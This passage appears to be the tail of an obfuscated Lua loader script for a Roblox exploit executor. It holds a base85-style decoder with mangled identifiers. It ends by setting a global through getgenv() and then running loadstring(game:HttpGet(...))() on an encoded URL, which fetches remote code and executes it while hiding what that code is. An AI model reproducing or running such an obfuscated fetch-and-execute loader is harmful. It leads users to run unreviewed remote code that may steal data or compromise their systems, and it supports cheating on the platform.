D=T(d,c+f,c+f)U=w[D]if not U then j=false break end else U=84 end a=a*85+U end if j then local f=R(a/16777216)%256 local U=R(a/65536)%256 local T=R(a/256)%256 local w=a%256 if i==5 then D(l,q(f,U,T,w))elseif i==4 then D(l,q(f,U,T))elseif i==3 then D(l,q(f,U))elseif i==2 then D(l,q(f))end end c=c+i end a[f]=j(l)end end end end;(getgenv())[U(26502)]=U(26503);(loadstring(game:HttpGet(U(26504))))()